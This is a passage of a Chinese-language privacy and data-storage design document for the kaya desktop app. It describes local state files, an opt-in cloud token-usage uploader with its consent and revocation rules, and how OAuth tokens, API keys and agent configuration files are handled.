| 桌面 Codex 记忆控制与启动暂存 | `~/.kaya-host/codex-memory/`：`scopes/` 存擦除代际和锁，`pending/` 存待归档及处理中的 IM / CLI 问答，`domains/` 存桌面程序暂存、临时 Home 和共享 Home 清理回执 | Rust `ScopeAuthorityStore` / `SidecarLaunchPolicy` / `SharedTurnMemory` | 工作区命令不能访问此目录。清空同时清理旧问答，保留代际以阻止旧来源恢复。临时任务不召回或生成记忆。系统 App Server 受 Seatbelt 限制，出站限本机网关，命令进程不继承网关令牌。 |
| Codex 其他隔离运行目录 | `~/.kaya/codex-runtime/`（如 `system-domains/`） | Rust `CodexRuntimeHost` | 用于只读监督等隔离运行。此处的旧控制文件不能证明桌面记忆已清空。`~/.kaya/` 下的 `codex/`、`codex-runtime/` 及其点后缀变体均排除在诊断导出和受限读取之外。 |
| 本机 Codex 只读跟进 / 监督关系 | `~/.kaya/supervision.json`（0o600 原子写经 `supervision.json.tmp`）+ 持久锁 `~/.kaya/supervision.json.lock`（0o600） | Rust `SupervisorStore`（`supervision_tauri` 装配） | 用户主动清；只存实例锚 SHA-256 散列、范围与授权引用、owner `(session_id, epoch)`、观察水位及恢复状态，不存正文、终端输出、报告、原始路径/PID 或凭据；`supervision.json`、`supervision.lock`、`.lock`/`.tmp`/`.bak` 点后缀变体、点后缀嵌套与匹配通配形态（`supervision.json.*` / `supervis*`）全部纳入 Rust / TS 控制面拒写、受限回合敏感拒读与诊断导出排除（`export_excludes`）；桌面显式 trusted-read 不变 |
| Token 用量统计(2026-10-21) | `~/.kaya/usage/`(事件 JSONL,0o600;聚合仅在查询时内存计算,不落聚合文件) | Rust `usage_stats`(聊天 agent loop 与网关统一记账,`UsageMeter`) | 180 天保留;**只记计数与 provider / model / agent 标识,零内容**;**独立于 agent loop 的辅助调用**（快速决策 `llm_decide`、任务提炼、任务辅助）不计入统计。IM 模型调用在本机按可信渠道身份各记一笔 `source=im`，云端上传仍仅接受 `chat` 和 `gateway`;入口路由判定(`llm::decide::route_entry`,一次 3s 预算的轻量 LLM 调用,发生在 `usage_meter` 建立之前)同样不计入,`should_route_entry` 只是本地前置闸;**入口路由判定触发的瘦身回合仍在 agent loop 内,其用量照常计入** |
| 云端用量上传状态(2026-10-26;**2026-10-30 按部署分**) | `~/.kaya/usage/upload-<部署>.json`(cn / intl 各一份;0o600 原子写,目录 0700)+ `~/.kaya/usage/upload-<部署>.lock`(0o600 跨进程锁);旧版共享的 `~/.kaya/usage/upload.json` 作迁移源，双部署同源读回证明齐全后替换为无身份 tombstone | Rust `usage_upload_tauri`(命令层与后台 worker 写) | 常驻(关闭上传后不再推进同步游标 / 最近成功同步时间,但账号观察与身份隔离状态仍会更新;删除 `~/.kaya/usage/` 即失效);**只存上传游标、同意版本、账号/设备 id、桶粒度、上一次真正成功同步的桶粒度(`last_success_bucket_size`,只有 `hour` / `day` 元数据)、回填隔离、事件下界、撤销 floor、授权证据代际、事件文件普通/撤销永久字节排除区间、文件身份、替换开放桶时间排除、成功扫描高水位与固定归正桶、迁移 receipt、最近同步时间与供应商维度映射**——**不含 token / base_url / 供应商显示名 / 任何用量内容**;损坏按 fail-closed 停止上传 |
| App 版本元信息(显示用) | 内存(`AppInfo` runtime 字段,**不持久化**) | Rust `get_app_info`(`src-tauri/src/app_info.rs`,round-56) | 进程内,重启重读 |

**WorkTree isolated dev profile 的落点例外(2026-10-29)**:`npm run tauri:dev:isolated` 按 checkout 派生 profile id。该模式的 HOME、模型库、会话、终端历史、记忆、网关配置与请求/隐私事件分别落在 `~/.kaya-dev-home/profiles/<profile>/.kaya/` 对应子树,不是上表的正式版 `~/.kaya/`;登录令牌、BYOK API Key、OAuth token、tavily 与渠道凭据使用 `com.kaya.byok.dev.<profile>` 和对应 dev auth service。profile id 直接从 bundle identifier 后缀解析,env 缺失不会回退到正式版 vault;不读取或迁移正式版 / 旧共享 dev 凭据,prod 的条目、路径与 namespace 不变。deep-link 沿用已登记的 `kaya-dev`,真实 OAuth 登录与回跳在同机串行。

**旧共享状态迁移与退休**：CN/Intl 使用独立 `upload-cn.json` / `upload-intl.json` 与锁。迁移旧 `upload.json` 时，账号相等仅用于选择保守映射，不证明旧历史归属；账号不同也保留安装设备 id 与供应商首见映射，但清除同意并设置新-only 边界，且继承已知撤销限制；旧 pending receipt 重试按其原 payload 复验。旧源损坏或未来版本禁止建立默认目标；新版未来版本显示「请升级」，不推测旧程序的错误文案。

访问旧源的写路径统一先取旧共享锁再取目标锁。每个部署的迁移记录包含原始源字节 SHA-256、目标初始内容摘要、映射方式与 pending/verified 状态；先原子提交完整目标并真实读回，才提交 verified。中断只允许严格复验同源映射与未改变的 pending 内容后重试；既有目标没有 receipt 时绝不靠文件存在补造证明。退休另按旧共享→CN→Intl 顺序非阻塞取锁，只有两个有效目标的 verified receipt 均匹配当前同一源才原子替换旧文件为无账号/设备/映射的版本 tombstone。单部署、源变化、目标损坏/未来版本、读回不确定或锁忙均不据此宣布完成；可安全重试。tombstone 保留文件存在，使严格旧 reader fail-closed，避免缺文件被当成首次安装；不承诺磁盘取证擦除。正常目标后续授权修改保留迁移来源证明，无需再次读取旧身份。

- **可信状态与新同意**：本机 schema v2 使用稳定的授权证据代际。旧 schema v1 的开关、consent、原因字段无法证明历史归属，统一停传并取消旧同意；保留明确的换号/撤销限制，其余标为 `legacy_unverified`。普通重新同意默认只上传新用量；账号切换与 legacy 迁移保留稳定 device id。新-only / 撤销重同意在授权命令中先取 coverage：成功时以 `server_time` 记录事件下界，稳定 device 从数学 ceiling 的完整桶开始（精确对齐时新桶不跳过），撤销后的新设备可从当前桶起点上传授权后事件；未取得 coverage 时保持 pending，在首个同步 coverage 以当时云端时间同时重设事件下界和游标，此离线回退不保留此前中间桶。授权时还记录事件 JSONL 的字节高水位，聚合排除授权前已存在的行，包括带未来时间戳的旧事件；身份隔离关开另记录关闭起止字节区间，只排除关闭期间追加的行，保留此前已授权及重开后追加的事件。显式历史授权只清除普通账号/legacy 排除区间；撤销重同意时已有的物理字节另存为永久排除，并清除旧设备归正记录，跨换号和显式历史仍不得出桶。升级前已完成撤销重同意但缺少捕获标记的状态，首个同步必须在锁内把现存物理字节保守拍成永久排除、清旧归正并建立高水位，同时在边界确认后把不可降低的撤销 floor、事件下界与游标单调提升到 coverage 当前时间的数学 ceiling，永久避免开放累计桶被不完整值覆盖，落盘后才可聚合；空 map、文件退休和显式历史均不重置该标记，失败重试不重拍快照。所有排除区间绑定文件身份，删除重建后不复用旧偏移。同名替换或截短的首轮仍隔离整个现存前缀；只有完整读取且整轮同步成功后，才把普通排除及已启用的撤销永久排除重绑为新文件身份下的该前缀、清除旧身份归正并推进高水位，同时记录替换时仍开放的桶；该文件在此桶内的后续事件继续隔离，避免缺少旧文件前缀的累计值覆盖云端既有值，后续桶可正常参与聚合；失败不写回这些变化。文件删除不提前退休仍有效的开放桶标记，只有桶已低于当前云端保留边界才在成功同步后回收。成功同步持久化带文件身份的扫描高水位；对落后于游标的新事件，只有该基线之后新追加且通过字节成员校验的字节才在首次同步归入当时窗口并持久固定桶，同文件已扫描前缀不得重新归正，失败不推进高水位或归正状态，后续不得改桶；账号/legacy new-only 边界在首个成功同步前不使用该归正，保留故意跳过的半截桶。跨 UTC 日写入也会按文件字节高水位与当前桶归正记录纳入有界候选扫描，显式历史回填保留并复用该固定桶，不把事件按原始落后时间再传一次。确认事件文件删除后，对应排除、归正与高水位元数据随成功同步退休；真正退休元数据的那一轮先按旧归正记录的固定 `bucket_start` 登记桶隔离（历史桶跨度**统一取清理前状态的部署粒度** `bucket_size`，不逐条追溯记录各自粒度；当轮开放桶取当前 coverage 粒度，同起点取较长跨度），然后才清排除 / 归正 / 高水位；这些标记只在全批成功与代际复核后写回，不随同步轮次增长，并受既有 `retention_floor` 退休，后续桶恢复聚合。身份隔离的关闭快照与关闭状态变更处于同一跨进程锁临界区，重复同意已 enabled 状态不重拍边界。旧 mismatch pending 仅按原 payload 通过 receipt 校验，完成后恢复 legacy 的安装设备与首见映射。离线 pending 后在线重开会消费新的授权 coverage 并重拍边界。历史抑制期间粒度变化从旧游标所在的新粒度桶继续：该桶完全位于授权窗口内时从桶起点重发，否则等待下一桶；同身份关开不覆盖尚未同步的授权游标。之后明确授权完整历史时，在同一 device id 上发送完整累计桶，由云端覆盖去重。当前可信同账号的普通关闭后重开仍可回填关闭期间用量，同一设备累计值不得缩小。
- **独立历史授权**：`account_change` / `legacy_unverified` 需另点「回填最近 30 天历史」并确认；本机事件不含账号归属，历史可能包含以前账号期间的用量。普通开启和历史确认分别绑定预览时的部署、账号、登录及授权证据代际；后端等待在途操作后持文件锁复验。A→B→A 或代际改变会拒绝旧确认，零启用/零回填，刷新后重试；普通轮询不改变 scope。关闭上传不要求 scope。
- **不可放宽的撤销边界**：当前已撤销时无历史入口。明确重新同意后换新 device，并把持久 `revocation_floor` 提升至本次新授权起点；所有上传和历史回填下界均取它与其它范围的最大值。换号 A→B→A、普通开关、旧状态迁移及历史确认均不能抹掉或降低此界限；撤销前及撤销后未重新授权期间的用量永不补传。新授权窗口可在后续符合条件时单独授权回填，实际范围可能短于 30 天，界面显示限制日期。

**云端 Token 用量上传(2026-10-26,客户端已实现,默认关闭)**:kaya 客户端**内置**云端 Token 用量上传器,但**默认关闭** —— 未登录、或用户没有在设置页显式同意之前,**不产生任何摄入请求**(零上传)。用户在设置页「数据共享」→「云端 Token 用量」勾选开关后,会先展开一份「会上传 / 不会上传」的清单,点「确认并开启」才生效;同意版本记为 `kaya-usage-upload-v2`(写在本机状态文件里;**版本变更 ⇒ 旧同意作废,需重新确认一次**)。

- **上传内容**:按 UTC 小时或天聚合的**用量桶**。每个桶 = 来源(`chat` / `gateway`)+ agent 标识 + 归一化后的供应商键 + 模型 id + `prompt` / `completion` / `total` token 计数 + 请求次数。**桶值是累计值**(同一桶重复上传由服务端覆盖,不翻倍)。**设备 id 随每一批用量一起发送**(批次信封的 `device_id` 字段),用于服务端把用量归属到本设备。**设备注册 / 更新**(每轮**有桶**的同步开始前,向云端登记 / 更新这台设备的那一次请求)请求体共四个字段:设备 id、操作系统平台家族(`macos` / `windows` / `linux`)、kaya 应用版本、同意版本 —— 其中平台与应用版本**只随设备注册发送,不随用量桶发送**;**主机名与硬件指纹一律不上传**(平台只到 OS 家族一级)。注册请求是**幂等**的(同一设备重复登记只是更新),但它**每轮有桶的同步都会发一次**(不是只在首次同意时发一次)。
- **供应商键只有四种形状**(`preset:<preset_id>` / `builtin` / `cli` / `custom`)。**绝不上传** `p_` 开头的设备级 provider id、供应商自定义名称、`base_url`、自定义请求头、API Key 与 OAuth token。
- **归一化兜底只计数、本地 warn、零原文(2026-10-26)**:`provider_id` 既不是 `builtin` / `cli` / `custom`、也不是完整的 `p_[0-9a-f]{8}` 形状时归一为 `custom`(完整 `p_` 形状但模型库里没有带合法 `preset_id` 的条目是**正常**路径 —— 自定义供应商,同样归 `custom`,但**不算兜底、不计数**);`model_id` trim 后为空 / 超 200 字符 / 含控制字符时归一为 `default`。命中兜底的事件**只在同步日志里记计数**(`normalized_providers` / `normalized_models`,成功与失败两条路径都带,命中即该条升为 warn 级),**零原文、零逐条留痕** —— 兜底本身就是拦住「误填的 base_url / 超长自由文本」上云的闸。
- **绝不上传**:对话正文、文件内容与路径、仓库信息、当前工作目录(cwd)、主机名与硬件指纹、逐请求的原始事件记录。登录 JWT 只用于请求鉴权,**不写入上传内容**。
- **设备标识**:随机生成的 `d_` + 16 位小写 hex(本机生成并持久化,不采集任何硬件信息)，作为稳定的安装标识；**账号切换与旧状态迁移不改变设备 id**，云端凭 `user_id + device_id` 区分不同账号的桶。云端撤销后不自动换新，只有用户显式重新同意才生成新设备标识。每次换账号仍会作废旧 consent，未重新确认前本机零上传；账号隔离由授权窗口承担，不再通过换设备 id 实现。
- **首次与回填上限**：没有旧上传状态的首次同意仍可回填最近 30 天，受本机记录、云保留期和当前授权窗口共同限制；无状态期间未被观察的换号无法识别，可能包含旧账号用量，预览明确披露。旧 schema v1 已有状态不适用此首次规则，按上文默认仅新用量。桶按新到旧累计上传，当前桶无需等整点，全部批次成功才推进游标。`retention_days` 钳至 180 天；零保留期为空窗口；明显不合理的云时钟拒绝使用。
- **账号观察**：即使关闭上传也跟踪当前登录账号。观察到换号即作废同意并隔离历史，设备 id 不变；明确历史授权的例外与不可放宽的撤销边界见上文。
- **账号切换 / 撤销**:被观察到的换账号后,默认不把旧账号历史传给新账号（单独历史确认仍受上述撤销边界约束）；重新同意时先取云端 coverage，以 `server_time` 记录事件下界和完整桶边界；离线时由首个同步 coverage 同时重设二者，设备 id 不变；之后明确授权完整历史时在同一设备上覆盖旧桶。云端撤销设备后客户端立即停止上传并显示「已撤销」,重新同意才恢复(生成新设备标识、只传新数据，当前桶无需等整点)。发现账号已变后**不再发后续云端请求**(设备注册请求也在账号代际复核之后才发),也不把旧代际的结果写回状态。401 强制刷新后的重放同样在缓存新 token 与第二请求前复核取消与代际,缺守卫 fail-closed;取消统一按本轮跳过收尾。
- **关闭上传不删云端**:关开关只是停止本机后续同步,**不删除**已上传的数据(客户端没有云端 DELETE 路径);现有 Users DELETE 只软撤销，purge 只删用量桶且保留设备行；网站目前没有撤销按钮。历史设备列表清理仍需 Users/网站跨仓补齐，不宣称本次升级已清零。
- **本机游标状态**:上传游标、同意版本、账号绑定、设备 id、桶粒度、回填抑制原因、授权边界复核标记、**事件下界**(`events_not_before` = **身份隔离**场景的授权当下)、事件文件字节排除区间与关闭快照、最近成功同步时间与 `provider_key` 首见映射记在 `~/.kaya/usage/upload-<部署>.json`(cn / intl **各一份** —— 两套独立的云端与账号不得共用一份状态,否则账号 id 来回翻转会被判成「换账号」;目录 0700 / 文件 0600 / 原子写);同机多进程用 `~/.kaya/usage/upload-<部署>.lock` 加锁(锁覆盖「锁内重读状态 → 聚合 → 全部 HTTP → 写回游标」全程);状态文件损坏或读错误一律 fail-closed(停止上传,不重建后继续传)。失败**不推进游标**,下一轮重试同一批；边界例外是身份边界首个 coverage 与历史抑制期间的粒度变化，会在聚合前持久化下一完整桶，后续失败不回退该边界。**但那次边界写入的桶粒度不算「上一次成功同步的粒度」**：缺失文件的历史归正桶跨度只认 `last_success_bucket_size`（同样是本机粒度元数据，只有 `hour` / `day`，**不上传云端、不进状态 DTO**），它只在**整轮同步成功**后前进，失败的轮次不推进；旧状态文件没有该字段时，粒度变化 / 授权边界会先凭 `last_sync_at` 或非空归正记录把**改写前**的粒度补成锚再落盘，因此该保护只覆盖**升级后新发生**的轮次 —— 旧版构建已经把粒度改错并失败的历史损坏没有留下可识别证据，无法事后修复。游标在**常规同步轮内单调不减**；撤销后新设备与可信同账号完整回填可在授权处重定基，账号 / legacy 显式完整回填成功后也按云端当前桶重定基，保证后续增量续传；新-only 授权则从下一完整桶开始，避免半截累计值覆盖旧桶。**本机用量文件读不动**(权限 / 目录占位 / I/O 错误)与「某一行写坏了」是**两件事**:前者让**整轮失败**(零摄入、零游标推进),并按可重试错误退避后自动重试(不会把一整天的数据悄悄漏掉);后者只丢那一行,其余桶照常上传。**本机模型库读不动**(损坏 / 读错误 / 结构非法)同样让**整轮失败**(零摄入、零游标推进)—— 供应商维度映射(`provider_key` 归一)不确定时不得发桶;从上传器视角这是**本机瞬时 I/O 故障**,按**可重试**错误退避后自动重试(不是永久错误、不会停掉自动同步)。
- **诊断日志**:本机 app_log 只记**固定错误码与计数**(批数 / 桶数 / 接受数 / 写入数 / 丢弃数 / 跳过数 / 归一化兜底计数),**不记**桶内容、时间戳、账号、供应商名、模型清单或文件路径;命中归一化兜底(见上)时该条升为 warn 级,内容仍只有计数。
- **调度**:后台 worker 每 60 秒检查一次开关 / 账号 / 退避到期 / 网络恢复;两条实际同步之间**兜底**间隔 ≥5 分钟。**退出前补发**:应用退出前 `drainBeforeClose` 会 best-effort 触发一次 `usage_upload_sync_now`,与其他退出收尾共享 10 秒 drain 上限;失败不阻止退出,未登录 / 未同意 / 已撤销时零网络。**用量事件驱动(2026-10-26)**:聊天 / 网关的用量事件**成功落盘后**即唤醒 worker,经 ~5 秒 trailing debounce 合并连续事件后**近实时**上传(不受 5 分钟兜底间隔限制);写失败不触发。事件路径**不绕过**任何闸门:退避阶梯 / 自动暂停 / 等登录代际 / 未同意 / 已撤销一律照旧生效,未登录 / 未同意 / 已撤销时**零网络**。上传在途期间到达的新事件记为待办,本轮结束后自动补一轮(不丢通知、不并发上传)。「近实时」**不是硬实时保证**:一轮聚合窗口的上界取云端 `coverage.server_time`,刚在该上界之后写入的事件由**后续轮次的游标窗口**补传(桶是累计值)⇒ 不丢。同意 / 账号变化 / 手动同步仍是**立即**唤醒,不受 debounce 影响;**重新同意 / 换账号后**运行时闸复位,不会被「两次实际同步 ≥5 分钟」挡住。跨进程锁被占用(同机另一个 kaya 进程正在同步)按**常态竞争**处理 —— 自动路径本轮跳过、**不记错误、不进退避阶梯**,待办保留、后续自然重试;手动同步会在状态里显示该错误码(用户看得见「另一个 kaya 进程正在同步」),但同样不进退避阶梯,可立即重试。**有效窗口下界(游标 / 保留边界 / 事件下界)领先云端时间**时(普通同账号关闭上传 / 换账号会把游标推到下一个用量桶，身份隔离状态下的同身份关开保留授权游标,水位取 `max(既有游标, 下一桶边界)` —— **单调不减**,本机时钟被调早也不回退;账号切换 / legacy 的新-only 重新授权优先在命令中取得云端 coverage；离线时由首个同步 coverage 按当时云端时间重设事件下界与游标，在线授权后的延迟同步保留中间完整桶；历史抑制期间换粒度按旧游标与授权下界确定新粒度完整起点),聚合窗口为空 ⇒ 本轮**跳过**:零聚合、零设备注册、零摄入；已确定边界后的等待轮不再写游标(首个 coverage 与历史抑制期间粒度变化的边界落盘是例外;游标在同步轮内**单调不减**,不得被拉回云端时间 —— 拉回会把关闭期间的事件补传)。这段**等待期不算「同步成功」**:不刷新「上次成功同步」时刻、不清掉既有错误码;但仍计入 5 分钟兜底间隔(否则等待期会退化成每 60 秒一次的 coverage 轮询)。**等待期内事件驱动路径同样受这条 5 分钟间隔节流**(事件路径本来为「近实时」放开,但等待期每轮必然是「跳过」,放任它会把等待变成「每来一个用量事件就拉一次 coverage」的高频轮询);等待期里的待办用量事件**不丢失**,间隔到期后自动补一轮。**限流(429)的中途恢复**:回填采用部署级独立限流(建议 10 请求/分钟/用户),批量回填可能遇到 429;撞 429 时客户端按服务端实际返回的 `Retry-After` 等待后**重发当前批**(前面成功的批**不重发**、游标**不提前推进**,全部批次成功后才推进;桶值是累计值 ⇒ 重发是幂等覆盖,不会重复计数),直到该批成功或出现非 429 错误 —— 避免「整轮从第 1 批重来」在限流下永远传不完。**这段等待可被打断**:用户点「关闭上传」时,在途同步在请求边界与等待期间立刻停下(取消**不是错误、也不是成功同步**:不刷新「上次成功同步」、不清错误码、**不推进游标**,待办用量事件保留),关闭立即生效 —— 用户不必等满服务端给的 `Retry-After`。整轮级别的 429 按服务端 `Retry-After` 退避(单次等待钳到 **1 小时上限**;单批连续 429 等待达到 **60 次**后,上抛可重试 429 交给整轮退避阶梯 —— 避免服务端给出超长 `Retry-After` 时一轮同步被无限挂住、一直占着跨进程锁与「同步中」状态;游标未推进 ⇒ 下一轮重发整轮累计桶,幂等安全),5xx 与网络失败按 1m→2m→4m→8m→16m 退避。取登录令牌失败时按类别分流:网络 / 超时进同一张退避阶梯(网络恢复后自动重试),登录态失效等下次登录态变化再试,其它本地永久错误才停止自动重试。
- **界面口径**:设置页展示开关、同意 / 撤销状态、**上传范围说明**(目的 + 自动同步说明)、**JWT 只用于请求鉴权的独立安全说明**、首次回填进度、上次**成功**同步时刻(`last_sync_at` 随本机状态持久化,重启后仍可读;账号切换 / legacy 新-only / 撤销重同意清空,可信同账号普通重开保留)—— 时间值是 UTC RFC3339,**展示层换算成本机时区的可读本地时间**(无法解析的值**保留原文**,不显示 `Invalid Date`;`null` 显示「尚未同步」)与上次失败(`last_error` 仅进程内);另展示最近结果 `last_result`(`synced` / `no_new_data` / `waiting_next_bucket` / `already_syncing` / `skipped` / `error`)、成功更新桶数、`skipped` 的固定原因码 `last_result_reason`(界面按原因区分「取消前可能已发出部分批次」与「零发送」)与等待游标(同样是本机时区的可读时间;**上传桶 / 游标 / wire 仍是 UTC RFC3339**,只改展示层),手动「立即同步」因此能区分成功、无新数据、等待、已在同步与失败。**失败以友好文案展示**(固定错误码映射为双语说明),**原始固定码只留在 `data-error-code` 属性里供诊断**,界面**不显示原始错误串**;同步在途时另显示一枚**独立**的「同步中…」徽标 —— 它**不替换**表示开 / 关的主状态徽标(用户始终看得到上传开没开),自动同步完成后「立即同步」仍作为手动兜底可用;**「正在回填」只在真的已开启(同意有效)且首次回填尚未跑完时显示** —— 未开启 / 同意已过期时不显示回填进度。前端**不接触任何原始桶**,上传内容全部在 Rust 侧本地聚合后发出。
- **用量事件部署归属**：新桌面 Chat/网关事件记录 `cn` 或 `intl`（由 bundle identifier 确定），云聚合仅接收当前部署；独立 CLI 无云部署选择，新事件记 `local`，仍保留本机统计，但不进入 CN/Intl 云同步。未知标记不上传。旧无标记事件无法核验归属，为兼容仍可由两个部署上传；这些事件不会因升级被追认身份。回填最多 30 天且受本机实际记录、保留期与授权窗口限制；未记录或已滚动删除的历史无法回填。
- **云端备份残留 ≤30 天**由云端账号与用量服务侧保证。**云端接口属官方账号与用量服务,客户控制台看板属官方网页控制台**;用户可见的云端数据条款由相应网站的隐私政策约束。

**聊天临时图片的已知边界(2026-10-03)**:boot 清扫以进程为单位、以
`~/.kaya/tmp-images` 根为对象 —— dev app(`com.kaya.dev`)与 prod 并行
运行时,一方 boot 会清掉另一方仍在期的整个 tmp-images 根目录,另一方
已发消息上的「发送给 agent」路径随之悬空(按钮点击后 agent 读不到
文件)。接受为设计边界:tmp-images 本就不承诺跨进程存活,dev/prod
并行只是让这个窗口从「重启」提前到「对方启动」;图片本身仍只活当次
会话,无额外泄露面。

**App 版本元信息**(round-56, 2026-06-28):`get_app_info` Tauri 单例
命令从 `tauri::Builder` + `env!` 宏读 version / product_name /
git_commit / build_time / target triple / identifier,Settings → 「关于与更新」
页面和 Chat 空状态显示。**不写 localStorage、不写 audit JSONL、不写
磁盘** —— 纯内存,重启重读。详见
[`docs/superpowers/specs/2026-06-28-app-version-display-design.md`](./superpowers/specs/2026-06-28-app-version-display-design.md)。

**API Key** 只发到 LLM 鉴权 header,进 conversation JSON / audit JSONL
时会作为 scrub 类别处理。审计日志只记"用了哪个 provider",不记 key
内容。

**OAuth token 的口径(2026-10-17,Phase 3)**:与 API Key 同级——只进 LLM
鉴权 header(`Authorization: Bearer`),由 Rust `resolve_bearer` 在发送期
解析(临期先 refresh、401 强制刷新重试一次),**前端结构性拿不到 token**
(`provider_oauth_*` 的 wire DTO 只有状态 / user_code / 验证 URL / 固定
哨兵);IPC 白名单显式拒收 `llm_oauth_*`(通用 `secret_get/set/delete`
读不到、写不进该域)。登录态是**易失**的:flow entry 与 expired 标记只在
Rust 进程内存,重启后按 keychain token 存在性重新派生;前端的 OAuth
状态缓存(`oauthStates`)不写 zustand persist。**「退出登录」只清本地
keychain token + 内存态,库文件与 `auth_kind` 不动,也不通知任何服务端**
(服务端 token 按自身过期策略失效)。

**agent 配置文件是模型库条目的投影(2026-09-10)**

Agents 面板「使用」写入的四个 agent 配置文件(`~/.claude/settings.json`、
`~/.kimi-code/config.toml`、`~/.config/opencode/opencode.json`、
`$CODEX_HOME/kaya.config.toml`)不再是**一次性快照**,而是模型库当前条目的投影 ——
库的增 / 改 / 删(`model_library_upsert` / `model_library_delete`)会把差异收敛进
去(`src-tauri/src/agent_model_sync.rs`)。

- **投影也包含思考档位键(2026-10-24)**:模型库的思考能力 / 档位会投影成各家
  原生配置 —— kimi `models.<alias>.support_efforts` / `default_effort`、codex
  profile 的 `model_reasoning_effort`、opencode 条目的 `options.reasoningEffort` 与 `variants.<档位>.reasoningEffort`、
  claude `env` 的 `ANTHROPIC_DEFAULT_{OPUS,SONNET,HAIKU}_MODEL_SUPPORTED_CAPABILITIES`
  与顶层 `effortLevel`。Claude 普通默认档(low / medium / high / xhigh)低于会话内
  `/effort` 选择;`max` 不持久投影,仍可由运行时配置做 session-only 选择。旧版写入的
  最高优先级 `env.CLAUDE_CODE_EFFORT_LEVEL` 会在受管配置迁移时摘除。这些键只表达
  「能力与档位」,**不含任何凭据与端点**;思考能力 / 档位等模型元数据也会按现有
  脱敏管道用于配置优化分析(`agent_config_analyze` 的 `model_metadata`)。没有声明时
  摘键,不写空值。
- **删条目 = 把明文 key 从 agent 配置文件里移除(隐私正向)**:此前删掉库条目后,
  agent 配置文件里的 base_url / model / **明文 API key** 原样留着,而 UI 因为列表里
  已无匹配条目反而显示「没在用」——密钥以明文形态躺在别处、界面说没这回事。现在
  删除会把 kaya 托管的那部分从 agent 配置里移除(含 kaya 写入的凭据字段);库条目
  的 key 被清空时,同样把配置文件里遗留的明文 key 一并清掉(apply 契约新增
  `clear_api_key` —— 旧契约里「空 api_key」只表示「保留现有 key」,清不掉)。
  **收敛范围限于当前处于绑定关系的 agent**:绑定记录是 v2.2.1 才有的,条目若在
  **升级前**(v2.2.0 及更早)就被删除,那份配置里既没有绑定、也没有条目与之对应,
  kaya 无从判定「这是自己写的、该收回去」——这种存量残迹**不会被自动清理**
  (没有绑定就自动 un-apply 会误删用户自己的配置)。它只被记一条 warn 级
  app_log(事件 `agent_binding_stale`,payload 只有 `agent_id`,不含端点值 / key);
  用户对该 agent 重新点一次「使用」即可收敛,想回到 kaya 接管前的值只能手动
  恢复 `.bak`。
- **写入 claude 配置时会摘掉冲突的 `ANTHROPIC_API_KEY`(写入点行为,2026-09-10
  复审 n4)**:claude-code 的凭据字段是 `ANTHROPIC_AUTH_TOKEN`(第三方中转的事实
  标准),而 Claude Code 把同时存在的 `ANTHROPIC_API_KEY` 与它判成冲突 —— 所以
  **apply 的写入分支**在写入 `ANTHROPIC_AUTH_TOKEN` 时会顺手移除
  `ANTHROPIC_API_KEY`(第三方中转工具的通行做法)。这是「写入新凭据时去冲突」,不是
  「kaya 的 key 归 kaya 管」:`clear_api_key` 分支与 un-apply **都只摘 kaya 自己
  写过的 `ANTHROPIC_AUTH_TOKEN`,一概不碰 `ANTHROPIC_API_KEY`** —— 那个键可能是
  一把 kaya 从未写过的用户密钥,删它等于替用户毁钥。
- **绑定记录不含密钥**:「谁在用哪条」记在库文件顶层 `bindings`
  (2026-10-16 供应商分层起值为对象:
  `{"kimi-code": {"provider_id": "p_ab12cd34", "model_id": "kimi-k2-0905-preview", "via_gateway": true}}`),
  只存 agent id → (provider id, 模型 id) 的映射;API key 始终只在
  keychain(`llm_api_key_<provider id>`),绑定不引入任何新的密钥落盘面。形状降级是**逐条**
  的:整个键不是对象时按空处理,对象里只有非法的那一对被丢弃、合法绑定照常保留
  (不整表清空 —— 否则下一次落盘会把用户其余有效绑定一起写掉);一条都不剩时**删掉
  该键**,不在用户文件里留 `{}` 空壳。降级事实写 app_log,不让库读失败。
- **同步只动 kaya 托管的部分**:un-apply 精确到 kaya 自己写过的键(claude-code 的
  托管 env 键与带 `configured by kaya` 标记的 picker 行;kimi-code 的
  `providers."kaya-switch"` / `models."kaya-switch/main"` / 仅当等于 kaya 别名时的
  `default_model`;opencode 的 `provider.kaya` / 仅当 `kaya/` 前缀的顶层 `model`;
  codex 的 profile 与生成的 catalog 两个 kaya 文件,外加 2026-09-09 之前版本直接写在
  Codex 官方配置里的痕迹 —— kaya 的 provider 指针 / 顶层模型名 / catalog 指针 /
  带**明文 bearer** 的 `[model_providers."kaya"]` 块),**用户自己的字段 / 其它
  provider / 其它 picker 行一律保留**;**同步(apply / un-apply)只作用于有绑定的
  agent** —— 无绑定的 agent 不会被写入、不会被 un-apply。身份登记与陈旧残迹检测
  (见下)会对**无绑定**的受支持 agent 的配置文件做一次**只读**检查(读 kaya 标记与
  当前端点值):不写内容、不改配置 —— 与所有读取路径一样,它可能顺带把过宽的旧文件
  权限收紧到 0o600(`read_json_object` / `read_toml_table` 的既有行为)。值全同则
  一个字都不写盘(不刷 `.bak` 噪音)。绑定指向的条目已不在库里
  时(崩溃 / 掉电残渣)读路径会补一次 un-apply 并清掉绑定 —— 否则界面显示「没在用」
  而 agent 仍在用已删条目的端点与明文 key。
- **不恢复 apply 之前的用户旧值**:那些值在 kaya apply 时已被覆写,任何地方都查不到。
  un-apply 的语义是「移除 kaya 托管的部分,让 agent 回到自己的默认行为」,不是回到
  用户原来的第三方 provider —— 这是明确记录的产品边界(需要旧配置请自行还原 `.bak`)。
- **启动 / 打开面板不做例行重写**:`model_library_list` 做迁移 + 身份登记 + 悬空绑定
  清理,`agents_model_config_get` 读前只做单 agent 登记,两者都不做库的增 / 改 / 删;
  编排里的收敛对三个命令都跑,但**值全同就一个字都不写盘** —— 只有「绑定仍在而 agent
  配置文件已被外部改过」(漂移,收敛回去)与「绑定指向的条目已不在库里」(悬空绑定,
  见上)这两种确需纠正的状态才会写 agent 配置。身份登记(adoption)的判定:升级用户此前用「使用」配过但没有绑定记录,配置文件当前
  (base_url, model) 恰好唯一匹配一条可解析条目时才补上绑定,0 条(用户自己配的)或
  ≥2 条(歧义)都不登记;认错比不认更糟(绑定错了会让下一次库变更覆写用户自己的配置)。
  登记还要求配置文件里存在 **kaya 自己写过的标记**(claude 的 `configured by kaya`
  picker 行 / kimi 的 `providers."kaya-switch"` / opencode 的 `provider.kaya` /
  codex 的 profile 或旧布局 base config 的 `model_provider = "kaya"`)—— **用户手写
  的配置不会被认领**,即使端点与库里某条逐字相同,也就不会在删除条目时被连带清掉
  (那会连他自己的 base_url / model / 明文凭据一起删光);标记读不出来按失败处理,
  不当「没有标记」放行。**改过端点导致与库里任何条目都对不上、或对应条目已被
